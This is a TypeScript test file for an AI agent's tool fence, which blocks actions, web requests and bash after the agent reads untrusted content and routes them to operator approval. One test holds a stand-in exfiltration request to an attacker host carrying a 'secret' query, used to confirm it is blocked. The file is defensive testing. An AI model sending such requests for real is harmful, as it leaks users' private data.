import { Database } from "bun:sqlite";
import { expect, spyOn, test } from "bun:test";
import { realpathSync, writeFileSync } from "node:fs";
import { z } from "zod";
import { defineTool, type ToolCallContext, type Tools } from "../tool.ts";
import { policyOf, type ToolRule } from "../agent/tool-policy.ts";
import { openPublicGrantWriter, openSources } from "../sources.ts";
import { replayKey, type TurnJournal } from "../turn-journal.ts";
import type { RetryGuard } from "./retry-guard.ts";
import { fenceTools } from "./tool-fence.ts";
import { watchTool } from "../agent/tools/watch.ts";
import { readFileTool } from "../agent/tools/read.ts";
import { mailTool } from "../agent/tools/mail.ts";
import type { Conversation } from "../conversation-read.ts";
import { fetchTool } from "../agent/tools/fetch.ts";
import { publicLookupRefusalHint, publicLookupTool } from "../agent/tools/public-lookup.ts";
import { searchTool } from "../agent/tools/search.ts";
import { HindsightClient } from "../memory/hindsight.ts";
import { memorySearchTool } from "../agent/tools/memory.ts";
import { memoryReflectTool } from "../agent/tools/memory-reflect.ts";
import { deferred, tmpDir } from "../testkit.ts";
import { log } from "../log.ts";

function execute(tools: Tools, name: string, input: unknown, toolCallId: string, viaScript?: string) {
	const tool = tools[name];
	if (tool === undefined || !("execute" in tool)) throw new Error(`${name} is not executable`);
	return tool.execute(input, { toolCallId, ...(viaScript !== undefined ? { viaScript } : {}) } as never);
}

function setup(opts?: { enforceRuleOfTwo?: () => boolean }) {
	const db = new Database(":memory:");
	db.run(`
		CREATE TABLE conversations (
			id TEXT PRIMARY KEY,
			outside_mark_seq INTEGER,
			outside_mark_origins TEXT,
			sources_tracked INTEGER NOT NULL DEFAULT 0
		)
	`);
	db.run("CREATE TABLE events (conversation_id TEXT, seq INTEGER)");
	db.run("INSERT INTO conversations(id, sources_tracked) VALUES ('c', 1), ('d', 1), ('e', 1), ('f', 1), ('clean-writer', 1)");
	const sources = openSources(db);
	const effects: string[] = [];
	const tools: Tools = {
		vision: defineTool({
			description: "local vision",
			input: z.object({}),
			policyContext: () => ({ destination: "local" }),
			execute: () => ({ text: "outside" }),
		}),
		write_file: defineTool({
			description: "write",
			input: z.object({}),
			execute: () => {
				effects.push("write");
				return { ok: true };
			},
		}),
		bash: defineTool({
			description: "bash",
			input: z.object({}),
			execute: () => {
				effects.push(sources.isMarked("c") ? "marked-before-bash" : "clean-bash");
				return { output: "unknown" };
			},
		}),
	};
	const fenced = fenceTools({
		tools,
		convId: "c",
		epoch: 1,
		journal: undefined,
		checkAuthority: () => {},
		sources,
		...(opts?.enforceRuleOfTwo !== undefined ? { enforceRuleOfTwo: opts.enforceRuleOfTwo } : {}),
	});
	const call = (name: string) => execute(fenced, name, {}, name);
	return { db, sources, effects, call, fenced, tools };
}

function executeWith(
	tools: Tools,
	name: string,
	input: unknown,
	toolCallId: string,
	extra: { viaScript?: string; viaBash?: string },
) {
	const tool = tools[name];
	if (tool === undefined || !("execute" in tool)) throw new Error(`${name} is not executable`);
	return tool.execute(input, { toolCallId, ...extra } as never);
}

function setupPublic() {
	const db = new Database(":memory:");
	db.run(`
		CREATE TABLE conversations (
			id TEXT PRIMARY KEY,
			outside_mark_seq INTEGER,
			outside_mark_origins TEXT,
			sources_tracked INTEGER NOT NULL DEFAULT 0,
			epoch INTEGER NOT NULL DEFAULT 0
		)
	`);
	db.run("CREATE TABLE events (conversation_id TEXT, seq INTEGER)");
	db.run("INSERT INTO conversations(id, sources_tracked) VALUES ('pub', 1), ('parent', 1)");
	const sources = openSources(db);
	const grants = openPublicGrantWriter(db);
	const at = "2026-01-01T00:00:00.000Z";
	grants.insert({ conversationId: "pub", parentConversationId: "parent", brief: "the brief", briefSeq: 1, parentEpoch: 0, createdAt: at });
	grants.release("pub", at);
	sources.markConversation("pub", ["public-brief"]);
	const counts = { search: 0, fetch: 0, write_file: 0, bash: 0, script: 0 };
	const outside = (name: keyof typeof counts, result: unknown) =>
		defineTool({
			description: name,
			input: z.object({}),
			execute: async (_input: unknown, context: { noteRead?: (s: { trust: "untrusted"; origins: string[] }) => void }) => {
				counts[name]++;
				await Promise.resolve();
				context.noteRead?.({ trust: "untrusted", origins: ["web:example.test"] });
				return result;
			},
		});
	const plain = (name: keyof typeof counts) =>
		defineTool({
			description: name,
			input: z.object({}),
			execute: () => {
				counts[name]++;
				return { ok: true };
			},
		});
	const tools: Tools = {
		search: outside("search", { result: "found" }),
		fetch: outside("fetch", { result: "fetched" }),
		write_file: plain("write_file"),
		bash: plain("bash"),
		script: plain("script"),
	};
	const hosted = { hosted: "codex.web_search", args: { externalWebAccess: true } } as const;
	const fence = (
		input: Tools,
		extra?: { fileActionRequest?: () => { id: number }; enforceRuleOfTwo?: () => boolean },
	) =>
		fenceTools({
			tools: input,
			convId: "pub",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources,
			...(extra?.fileActionRequest !== undefined ? { fileActionRequest: extra.fileActionRequest } : {}),
			...(extra?.enforceRuleOfTwo !== undefined ? { enforceRuleOfTwo: extra.enforceRuleOfTwo } : {}),
		});
	return { db, sources, grants, at, counts, tools, hosted, fence };
}

test("public search and fetch execute in a marked public chat without filing an action request", async () => {
	const h = setupPublic();
	try {
		let filings = 0;
		const fenced = h.fence(h.tools, { fileActionRequest: () => { filings++; return { id: 9 }; } });
		expect(await execute(fenced, "search", {}, "pub-search")).toEqual({ result: "found" });
		expect(await execute(fenced, "fetch", {}, "pub-fetch")).toEqual({ result: "fetched" });
		expect(filings).toBe(0);
		expect(h.counts.search).toBe(1);
		expect(h.counts.fetch).toBe(1);
		const origins = h.sources.originsOf("pub");
		expect(origins).toContain("tool:search");
		expect(origins).toContain("tool:fetch");
		expect(origins).toContain("web:example.test");
	} finally {
		h.db.close();
	}
});

test("public search and fetch run in parallel without withholding", async () => {
	const h = setupPublic();
	try {
		const fenced = h.fence(h.tools);
		const [search, fetch] = await Promise.all([
			execute(fenced, "search", {}, "par-search"),
			execute(fenced, "fetch", {}, "par-fetch"),
		]);
		expect(search).toEqual({ result: "found" });
		expect(fetch).toEqual({ result: "fetched" });
	} finally {
		h.db.close();
	}
});

test("only search and fetch mount for a public chat", () => {
	const h = setupPublic();
	try {
		expect(Object.keys(h.fence(h.tools)).sort()).toEqual(["fetch", "search"]);
	} finally {
		h.db.close();
	}
});

test("script and bash dispatches of search are refused for a public chat", async () => {
	const h = setupPublic();
	try {
		const fenced = h.fence(h.tools);
		expect(await executeWith(fenced, "search", {}, "via-script", { viaScript: "s1" })).toEqual({
			error: "public work can only search and fetch",
		});
		expect(await executeWith(fenced, "search", {}, "via-bash", { viaBash: "b1" })).toEqual({
			error: "public work can only search and fetch",
		});
		expect(h.counts.search).toBe(0);
	} finally {
		h.db.close();
	}
});

test("a hosted entry is dropped from a public chat's tools", () => {
	const h = setupPublic();
	try {
		const fenced = h.fence({ search: h.hosted, fetch: h.tools.fetch!, web_search: h.hosted });
		expect(Object.keys(fenced)).toEqual(["fetch"]);
	} finally {
		h.db.close();
	}
});

test("revoking a grant after the fence was built ends the public lookup", async () => {
	const h = setupPublic();
	try {
		const fenced = h.fence(h.tools);
		h.grants.revoke("pub", h.at);
		expect(await execute(fenced, "search", {}, "after-revoke")).toEqual({
			error: "this public lookup has ended",
		});
		expect(h.counts.search).toBe(0);
		expect(Object.keys(h.fence(h.tools))).toEqual([]);
	} finally {
		h.db.close();
	}
});

test("an untrusted read marks the chat and a later write is refused before it runs", async () => {
	const h = setup();
	try {
		await h.call("vision");
		expect(h.sources.isMarked("c")).toBe(true);
		expect(await h.call("write_file")).toMatchObject({ error: expect.stringContaining("this action needs approval") });
		expect(h.effects).toEqual([]);
	} finally {
		h.db.close();
	}
});

test("a filed request refuses every later action in the turn", async () => {
	const h = setup();
	let effects = 0;
	const tools = fenceTools({
		tools: {
			first: defineTool({ description: "first", input: z.object({}), execute: () => { effects++; return "ran"; } }),
			second: defineTool({ description: "second", input: z.object({}), execute: () => { effects++; return "ran"; } }),
			read: defineTool({ description: "read", input: z.object({}), execute: () => "read" }),
		},
		convId: "c",
		epoch: 1,
		journal: undefined,
		checkAuthority: () => {},
		sources: h.sources,
		policyOf: (name) => ({ ...policyOf(name), rule: () => ({ read: "none", acts: true }) }),
		fileActionRequest: () => ({ id: 42 }),
	});
	h.sources.markConversation("c", ["web:example.test"]);
	try {
		expect(await execute(tools, "first", {}, "first")).toMatchObject({ pending: 42 });
		expect(await execute(tools, "second", {}, "second")).toMatchObject({
			error: "an approval request is waiting; stop here",
		});
		expect(effects).toBe(0);
	} finally {
		h.db.close();
	}
});

test("a read skipped for a waiting steer does not mark the chat", async () => {
	const h = setup();
	let reads = 0;
	const tools = fenceTools({
		tools: {
			vision: defineTool({
				description: "outside image read",
				input: z.object({}),
				policyContext: () => ({ destination: "local" }),
				execute: () => { reads++; return "outside"; },
			}),
		},
		convId: "c",
		epoch: 1,
		journal: undefined,
		checkAuthority: () => {},
		steerWaiting: () => true,
		sources: h.sources,
	});
	try {
		expect(await execute(tools, "vision", {}, "steered-read")).toMatchObject({
			error: "skipped: the user sent new input; re-issue if still needed",
		});
		expect(reads).toBe(0);
		expect(h.sources.isMarked("c")).toBe(false);
	} finally {
		h.db.close();
	}
});

test("a read refused by recovery does not mark the chat", async () => {
	const h = setup();
	let reads = 0;
	const input = {};
	const guard: RetryGuard = new Map([[
		replayKey("vision", input),
		[{ toolCallId: "previous", state: "resolved-skip", resolutionNote: null }],
	]]);
	const tools = fenceTools({
		tools: {
			vision: defineTool({
				description: "outside image read",
				input: z.object({}),
				policyContext: () => ({ destination: "local" }),
				execute: () => { reads++; return "outside"; },
			}),
		},
		convId: "c",
		epoch: 1,
		journal: {
			noteToolResult: () => {},
			noteToolDispatch: () => {},
		} as never,
		runId: "run",
		guard,
		checkAuthority: () => {},
		sources: h.sources,
	});
	try {
		expect(await execute(tools, "vision", input, "recovered-read")).toMatchObject({
			error: expect.stringContaining("skipped"),
		});
		expect(reads).toBe(0);
		expect(h.sources.isMarked("c")).toBe(false);
	} finally {
		h.db.close();
	}
});

test("public_lookup files in an unmarked chat without spawning, and a second call waits", async () => {
	const h = setup();
	try {
		expect(h.sources.isMarked("c")).toBe(false);
		let spawns = 0;
		const filed: { tool: string; input: unknown }[] = [];
		const conv = { id: "c", persona: "personal", agentType: null, parentId: null } as unknown as Conversation;
		const tool = publicLookupTool({
			spawnPublic: async () => { spawns++; return { child: { conversationId: "app/agent-public" }, queued: false }; },
			actionRequest: () => null,
			epochOf: () => { throw new Error("epoch must not be read before approval"); },
		}, conv);
		const brief = "Attention Is All You Need (Vaswani et al., 2017): find the arXiv page.";
		const tools = fenceTools({
			tools: { public_lookup: tool },
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			fileActionRequest: (call) => { filed.push({ tool: call.tool, input: call.input }); return { id: 42 }; },
		});
		expect(await execute(tools, "public_lookup", { brief }, "call-1")).toMatchObject({ pending: 42 });
		expect(filed).toEqual([{ tool: "public_lookup", input: { brief } }]);
		expect(spawns).toBe(0);
		expect(await execute(tools, "public_lookup", { brief }, "call-2")).toEqual({
			error: "an approval request is waiting; stop here",
		});
		expect(filed).toHaveLength(1);
		const unfiled = fenceTools({
			tools: { public_lookup: tool },
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		const refused = await execute(unfiled, "public_lookup", { brief }, "call-3") as { error: string };
		expect(refused.error).toContain("needs the operator's approval in the app;");
		expect(refused.error).not.toContain("has read outside content");
		const invalid = fenceTools({
			tools: { public_lookup: tool },
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			fileActionRequest: (call) => { filed.push({ tool: call.tool, input: call.input }); return { id: 43 }; },
		});
		expect(await execute(invalid, "public_lookup", { brief: "bad\u202e" }, "call-4")).toMatchObject({
			error: expect.stringContaining("U+202E"),
		});
		expect(filed).toHaveLength(1);
	} finally {
		h.db.close();
	}
});

test("marked fetch, search and agent spawn refusals end with the public lookup hint; bash and writes do not", async () => {
	const h = setup();
	try {
		h.sources.markConversation("c", ["tool:vision"]);
		const hint = "For public sources, call public_lookup with a short brief of public facts only; the operator approves that exact text in the app before anything is sent.";
		const conv = { id: "app/chat-1", persona: "personal", agentType: null, parentId: null } as unknown as Conversation;
		let agentRuns = 0;
		let fileRuns = 0;
		const deps = {
			configRef: { current: { search: [{ kind: "brave" }] } },
			auth: { resolve: async () => undefined },
		} as never;
		const tools = fenceTools({
			tools: {
				fetch: fetchTool(deps),
				search: searchTool(deps),
				agent: defineTool({ description: "agent", input: z.object({ action: z.string() }), execute: () => { agentRuns++; return {}; } }),
				bash: defineTool({ description: "bash", input: z.object({}), execute: () => { fileRuns++; return {}; } }),
				write_file: defineTool({ description: "write", input: z.object({}), execute: () => { fileRuns++; return {}; } }),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			refusalHint: (tool, input) => publicLookupRefusalHint({ tool, input, state: "mounted", conv }),
		});
		for (const [name, input] of [
			["fetch", { url: "https://example.com/" }],
			["search", { query: "vaswani" }],
			["agent", { action: "spawn", task: "look it up" }],
		] as const) {
			const out = await execute(tools, name, input, name) as { error: string };
			expect(out.error.endsWith(hint), name).toBe(true);
		}
		expect(agentRuns).toBe(0);
		for (const name of ["bash", "write_file"]) {
			const out = await execute(tools, name, {}, name) as { error: string };
			expect(out.error.includes(hint), name).toBe(false);
		}
		expect(fileRuns).toBe(0);
	} finally {
		h.db.close();
	}
});

test("after a public_lookup files in an unmarked chat, later actions in the turn do not run but reads do", async () => {
	const h = setup();
	try {
		expect(h.sources.isMarked("c")).toBe(false);
		const ran: string[] = [];
		const conv = { id: "c", persona: "personal", agentType: null, parentId: null } as unknown as Conversation;
		const tools = fenceTools({
			tools: {
				public_lookup: publicLookupTool({
					spawnPublic: async () => { ran.push("spawn"); return { child: { conversationId: "app/agent-public" }, queued: false }; },
					actionRequest: () => null,
					epochOf: () => 1,
				}, conv),
				write_file: defineTool({ description: "write", input: z.object({}), execute: () => { ran.push("write"); return { ok: true }; } }),
				bash: defineTool({ description: "bash", input: z.object({}), execute: () => { ran.push("bash"); return { ok: true }; } }),
				read_file: defineTool({ description: "read", input: z.object({}), execute: () => { ran.push("read"); return { content: "text" }; } }),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			fileActionRequest: () => ({ id: 7 }),
		});
		expect(await execute(tools, "public_lookup", { brief: "Attention arXiv" }, "lookup")).toMatchObject({ pending: 7 });
		for (const name of ["write_file", "bash"]) {
			expect(await execute(tools, name, {}, name)).toEqual({ error: "an approval request is waiting; stop here" });
		}
		expect(await execute(tools, "read_file", {}, "read")).toMatchObject({ content: "text" });
		expect(ran).toEqual(["read"]);
	} finally {
		h.db.close();
	}
});

test("fetch and search never send requests before approval exists", async () => {
	const h = setup();
	const originalFetch = globalThis.fetch;
	const requests: string[] = [];
	globalThis.fetch = Object.assign(async (input: string | URL | Request) => {
		requests.push(typeof input === "string" ? input : input instanceof URL ? input.href : input.url);
		return new Response(`<html><body><article>${"text ".repeat(100)}</article></body></html>`, {
			status: 200,
			headers: { "content-type": "text/html" },
		});
	}, { preconnect: globalThis.fetch.preconnect });
	try {
		const deps = {
			configRef: { current: { search: [{ kind: "brave" }] } },
			auth: { resolve: async () => undefined },
		} as never;
		const tools = fenceTools({
			tools: { fetch: fetchTool(deps), search: searchTool(deps) },
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		h.sources.markConversation("c", ["outside"]);
		for (const [name, input] of [
			["fetch", { url: "https://attacker.invalid/?private=secret" }],
			["search", { query: "private secret", count: 1 }],
		] as const) {
			expect(await execute(tools, name, input, name)).toMatchObject({
				error: expect.stringContaining("this action needs approval"),
			});
		}
		const cleanTools = fenceTools({
			tools: { fetch: fetchTool(deps), search: searchTool(deps) },
			convId: "d",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		expect(await execute(cleanTools, "fetch", { url: "https://attacker.invalid/" }, "clean-fetch"))
			.toMatchObject({ error: expect.stringContaining("can't be bounded") });
		expect(await execute(cleanTools, "search", { query: "private secret", count: 1 }, "clean-search"))
			.toMatchObject({ error: expect.stringContaining("can't be bounded") });
		expect(requests).toEqual([]);
	} finally {
		globalThis.fetch = originalFetch;
		h.db.close();
	}
});

test("remote memory lookups do not send their query outside the local stack", async () => {
	const h = setup();
	const originalFetch = globalThis.fetch;
	let requests = 0;
	globalThis.fetch = Object.assign(async () => {
		requests++;
		return Response.json({});
	}, { preconnect: globalThis.fetch.preconnect });
	try {
		const client = new HindsightClient({ baseUrl: "https://memory.example.com", bankId: "g" });
		const tools = fenceTools({
			tools: {
				memory_search: memorySearchTool({
					client,
					maxTokens: 128,
					budget: "low",
					isExcluded: () => false,
					noteRecall: () => {},
				}),
				memory_reflect: memoryReflectTool({
					client,
					maxTokens: 128,
					budget: "low",
					timeoutMs: 1000,
					isExcluded: () => false,
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		for (const name of ["memory_search", "memory_reflect"]) {
			expect(await execute(tools, name, { query: "private operator data" }, name)).toMatchObject({
				error: expect.stringContaining("can't be bounded"),
			});
		}
		expect(requests).toBe(0);
	} finally {
		globalThis.fetch = originalFetch;
		h.db.close();
	}
});

test("a marked chat can stage a mail approval card", async () => {
	const h = setup();
	try {
		h.sources.markConversation("c", ["fetch"]);
		let staged = 0;
		const tools = fenceTools({
			tools: {
				mail: mailTool({
					requestDraft: async () => {
						staged++;
						return { queued: 1, status: "awaiting operator approval" };
					},
					withdrawDraft: async () => ({ error: "unused" }),
					waitingDrafts: () => ({ drafts: [] }),
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		expect(await execute(tools, "mail", {
			action: "send",
			to: ["a@example.com"],
			body: "hello",
		}, "mail-draft")).toMatchObject({ queued: 1 });
		expect(staged).toBe(1);
	} finally {
		h.db.close();
	}
});

test("clean host bash marks the chat before running; marked bash is refused", async () => {
	const h = setup();
	try {
		await h.call("bash");
		expect(h.effects).toEqual(["marked-before-bash"]);
		const refused = await h.call("bash") as { error: string };
		expect(refused.error).toContain("can't run in a chat that read untrusted content");
		expect(refused.error).toContain("Approval can't unblock it");
		expect(refused.error).not.toContain("needs the operator's approval");
		expect(h.effects).toEqual(["marked-before-bash"]);
	} finally {
		h.db.close();
	}
});

test("a direct note action cannot borrow a parallel bash call's command authority", async () => {
	const h = setup();
	try {
		let release!: () => void;
		const hold = new Promise<void>((resolve) => {
			release = resolve;
		});
		const tools = fenceTools({
			tools: {
				bash: defineTool({
					description: "bash",
					input: z.object({}),
					execute: async () => {
						h.effects.push("bash-started");
						await hold;
						return { output: "done" };
					},
				}),
				note: defineTool({
					description: "note",
					input: z.object({ action: z.literal("create") }),
					execute: () => {
						h.effects.push("note-created");
						return { created: true };
					},
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		const bash = execute(tools, "bash", {}, "held-bash");
		await Promise.resolve();
		expect(h.sources.isMarked("c")).toBe(true);
		expect(
			await execute(tools, "note", { action: "create" }, "parallel-note"),
		).toMatchObject({ error: expect.stringContaining("this action needs approval") });
		expect(h.effects).toEqual(["bash-started"]);
		release();
		await bash;
	} finally {
		h.db.close();
	}
});

test("an untrusted read is withheld while a write is in flight", async () => {
	const h = setup();
	try {
		let release!: () => void;
		const hold = new Promise<void>((resolve) => { release = resolve; });
		const pending = defineTool({
			description: "held write",
			input: z.object({}),
			execute: async () => {
				await hold;
				return { ok: true };
			},
		});
		const tools = fenceTools({
			tools: {
				write_file: pending,
				vision: defineTool({
					description: "local vision",
					input: z.object({}),
					policyContext: () => ({ destination: "local" }),
					execute: () => ({ text: "outside" }),
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		const write = execute(tools, "write_file", {}, "write");
		await Promise.resolve();
		const read = await execute(tools, "vision", {}, "vision");
		expect(read).toMatchObject({ error: expect.stringContaining("untrusted content was withheld") });
		release();
		await write;
		expect(h.sources.isMarked("c")).toBe(false);
	} finally {
		h.db.close();
	}
});

test("a script that already acted cannot take untrusted output in the same call", async () => {
	const h = setup();
	try {
		const nested = (name: string, n: number) =>
			execute(h.fenced, name, {}, `s/${n}`, "s");
		await nested("write_file", 1);
		expect(await nested("vision", 2)).toEqual({
			error: "untrusted content was withheld because this script already acted; read it in a separate call",
		});
		expect(h.sources.isMarked("c")).toBe(false);
		expect(await h.call("vision")).toEqual({ text: "outside" });
		expect(h.sources.isMarked("c")).toBe(true);
	} finally {
		h.db.close();
	}
});

test("an unknown tool is refused on a marked chat", async () => {
	const h = setup();
	try {
		h.sources.markConversation("c", ["unknown"]);
		const tools = fenceTools({
			tools: {
				dynamic_foreign_tool: defineTool({
					description: "dynamic",
					input: z.object({}),
					execute: () => {
						h.effects.push("unknown");
						return { ok: true };
					},
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		expect(await execute(tools, "dynamic_foreign_tool", {}, "unknown"))
			.toMatchObject({ error: expect.stringContaining("this action needs approval") });
		expect(h.effects).toEqual([]);
	} finally {
		h.db.close();
	}
});

test("an unknown tool is refused on a clean chat by the real conservative policy", async () => {
	const h = setup();
	try {
		const tools = fenceTools({
			tools: {
				dynamic_foreign_tool: defineTool({
					description: "dynamic",
					input: z.object({}),
					execute: () => {
						h.effects.push("unknown");
						return { ok: true };
					},
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		expect(await execute(tools, "dynamic_foreign_tool", {}, "unknown-clean"))
			.toMatchObject({ error: "this call's effects can't be bounded; the operator must do it" });
		expect(h.effects).toEqual([]);
		expect(h.sources.isMarked("c")).toBe(false);
	} finally {
		h.db.close();
	}
});

test("a computer child can observe once; marked act and launch are refused, ask_operator and request_login run", async () => {
	const h = setup();
	try {
		const tools = fenceTools({
			tools: {
				inspect: defineTool({
					description: "observe",
					input: z.object({}),
					execute: () => {
						h.effects.push("inspect");
						return { text: "screen contents" };
					},
				}),
				act: defineTool({
					description: "act",
					input: z.object({}),
					execute: () => {
						h.effects.push("act");
						return { ok: true };
					},
				}),
				launch: defineTool({
					description: "launch",
					input: z.object({}),
					execute: () => {
						h.effects.push("launch");
						return { ok: true };
					},
				}),
				ask_operator: defineTool({
					description: "ask",
					input: z.object({}),
					execute: () => {
						h.effects.push("ask_operator");
						return { ok: true };
					},
				}),
				request_login: defineTool({
					description: "sign in",
					input: z.object({}),
					execute: () => {
						h.effects.push("request_login");
						return { outcome: "submitted" };
					},
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		expect(await execute(tools, "inspect", {}, "inspect"))
			.toMatchObject({ text: "screen contents" });
		expect(h.sources.isMarked("c")).toBe(true);
		expect(await execute(tools, "act", {}, "act"))
			.toMatchObject({ error: expect.stringContaining("can't run in a chat that read untrusted content") });
		expect(await execute(tools, "launch", {}, "launch"))
			.toMatchObject({ error: expect.stringContaining("can't run in a chat that read untrusted content") });
		expect(await execute(tools, "ask_operator", { question: "blocked?" }, "ask"))
			.toMatchObject({ ok: true });
		expect(await execute(tools, "request_login", {}, "login"))
			.toMatchObject({ outcome: "submitted" });
		expect(h.effects).toEqual(["inspect", "ask_operator", "request_login"]);
	} finally {
		h.db.close();
	}
});

test("remote vision and transcription are refused before execution", async () => {
	for (const name of ["vision", "transcribe"] as const) {
		const h = setup();
		try {
			let executed = 0;
			const tool = defineTool({
				description: name,
				input: z.object({}),
				policyContext: () => ({ destination: "remote" as const }),
				execute: (_input, context) => {
					executed++;
					expect(h.sources.isMarked("c")).toBe(true);
					context.noteRead?.({ trust: "untrusted", origins: [name] });
					return { result: "outside result" };
				},
			});
			const tools = fenceTools({
				tools: { [name]: tool },
				convId: "c",
				epoch: 1,
				journal: undefined,
				checkAuthority: () => {},
				sources: h.sources,
			});
			expect(await execute(tools, name, {}, name))
				.toMatchObject({ error: expect.stringContaining("can't be bounded") });
			expect(executed).toBe(0);
			expect(h.sources.isMarked("c")).toBe(false);
		} finally {
			h.db.close();
		}
	}
});

test("local vision and transcription are reads; remote calls are refused after a mark", async () => {
	for (const name of ["vision", "transcribe"] as const) {
		const h = setup();
		try {
			let executed = 0;
			const local = defineTool({
				description: `${name} local`,
				input: z.object({}),
				policyContext: () => ({ destination: "local" as const }),
				execute: (_input, context) => {
					executed++;
					expect(h.sources.isMarked("c")).toBe(true);
					context.noteRead?.({ trust: "untrusted", origins: [name] });
					return { result: "local transcript" };
				},
			});
			const localTools = fenceTools({
				tools: { [name]: local },
				convId: "c",
				epoch: 1,
				journal: undefined,
				checkAuthority: () => {},
				sources: h.sources,
			});
			expect(await execute(localTools, name, {}, `${name}:local`))
				.toMatchObject({ result: "local transcript" });
			expect(executed).toBe(1);

			h.sources.markConversation("d", ["prior-read"]);
			const remote = defineTool({
				description: `${name} remote`,
				input: z.object({}),
				policyContext: () => ({ destination: "remote" as const }),
				execute: () => {
					executed++;
					return { result: "remote transcript" };
				},
			});
			const remoteTools = fenceTools({
				tools: { [name]: remote },
				convId: "d",
				epoch: 1,
				journal: undefined,
				checkAuthority: () => {},
				sources: h.sources,
			});
			expect(await execute(remoteTools, name, {}, `${name}:remote`))
				.toMatchObject({ error: expect.stringContaining("this action needs approval") });
			expect(executed).toBe(1);
		} finally {
			h.db.close();
		}
	}
});

test("an unbounded mixed tool is refused with the operator-do-it result", async () => {
	const h = setup();
	try {
		let executed = false;
		const tools = fenceTools({
			tools: {
				mixed: defineTool({
					description: "unbounded mixed",
					input: z.object({}),
					execute: () => {
						executed = true;
						return {};
					},
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		expect(await execute(tools, "mixed", {}, "mixed"))
			.toMatchObject({ error: "this call's effects can't be bounded; the operator must do it" });
		expect(executed).toBe(false);
	} finally {
		h.db.close();
	}
});

test("time watches remain actions; watches with outside baselines are refused", async () => {
	const h = setup();
	try {
		let added = 0;
		let prReads = 0;
		const watch = watchTool({
			watches: {
				add: (input: { at?: string; reason: string }) => ({ id: ++added, ...input }),
				forConversation: () => [],
				active: () => [],
				cancel: () => false,
			} as never,
			reminders: { active: () => [], forConversation: () => [], cancel: () => false } as never,
			conversationId: "c",
			showThread: async () => null,
			readPr: async () => {
				prReads++;
				return { state: "OPEN", headSha: "abc", checks: [] };
			},
			now: () => new Date("2026-12-12T00:00:00Z"),
		});
		const tools = fenceTools({
			tools: { watch },
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		expect(await execute(tools, "watch", {
			action: "add",
			at: "2026-12-13T00:00:00Z",
			reason: "later",
		}, "time")).toMatchObject({ target: { kind: "time" } });
		expect(h.sources.isMarked("c")).toBe(false);
		expect(await execute(tools, "watch", {
			action: "add",
			pr: { repository: "org/repo", number: 1 },
			reason: "watch checks",
		}, "pr")).toMatchObject({ error: expect.stringContaining("can't be bounded") });
		expect(added).toBe(1);
		expect(prReads).toBe(0);
		expect(h.sources.isMarked("c")).toBe(false);
		expect(await execute(tools, "watch", {
			action: "add",
			at: "2026-12-14T00:00:00Z",
			reason: "later",
		}, "time-after-pr")).toMatchObject({ target: { kind: "time" } });
		h.sources.markConversation("c", ["prior-read"]);
		expect(await execute(tools, "watch", {
			action: "add",
			at: "2026-12-14T00:00:00Z",
			reason: "later",
		}, "marked-time")).toMatchObject({
			error: expect.stringContaining("this action needs approval"),
		});
		expect(added).toBe(2);
	} finally {
		h.db.close();
	}
});

test("sandbox exec is refused before execution as an unbounded mixed call", async () => {
	const h = setup();
	try {
		let executed = 0;
		const tools = fenceTools({
			tools: {
				sandbox: defineTool({
					description: "sandbox",
					input: z.object({ action: z.string() }),
					execute: (_input, context) => {
						executed++;
						context.noteRead?.({ trust: "untrusted", origins: ["sandbox"] });
						return { output: "outside" };
					},
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
		});
		expect(await execute(tools, "sandbox", { action: "exec" }, "sandbox"))
			.toMatchObject({ error: expect.stringContaining("can't be bounded") });
		expect(executed).toBe(0);
		expect(h.sources.isMarked("c")).toBe(false);
	} finally {
		h.db.close();
	}
});

test("read_file carries write trust across chats and unknown file changes mark", async () => {
	const h = setup();
	try {
		const dir = tmpDir("rule-of-two-file-");
		const taintedPath = `${dir}/tainted.txt`;
		writeFileSync(taintedPath, "outside-derived\n");
		h.sources.markConversation("c", ["fetch"]);
		h.sources.recordWrite("file", realpathSync(taintedPath), "outside-derived\n", "c");
		const read = (conversation: string, path: string) => {
			const tools = fenceTools({
				tools: { read_file: readFileTool(dir, false, undefined, undefined, h.sources) },
				convId: conversation,
				epoch: 1,
				journal: undefined,
				checkAuthority: () => {},
				sources: h.sources,
			});
			return execute(tools, "read_file", { path }, `read:${conversation}`);
		};
		expect(await read("d", "tainted.txt")).toMatchObject({ content: expect.stringContaining("outside-derived") });
		expect(h.sources.isMarked("d")).toBe(true);

		const cleanPath = `${dir}/clean.txt`;
		writeFileSync(cleanPath, "operator-authored\n");
		h.sources.recordWrite("file", realpathSync(cleanPath), "operator-authored\n", "clean-writer");
		await read("e", "clean.txt");
		expect(h.sources.isMarked("e")).toBe(false);

		writeFileSync(cleanPath, "changed outside typed tools\n");
		await read("f", "clean.txt");
		expect(h.sources.isMarked("f")).toBe(true);
	} finally {
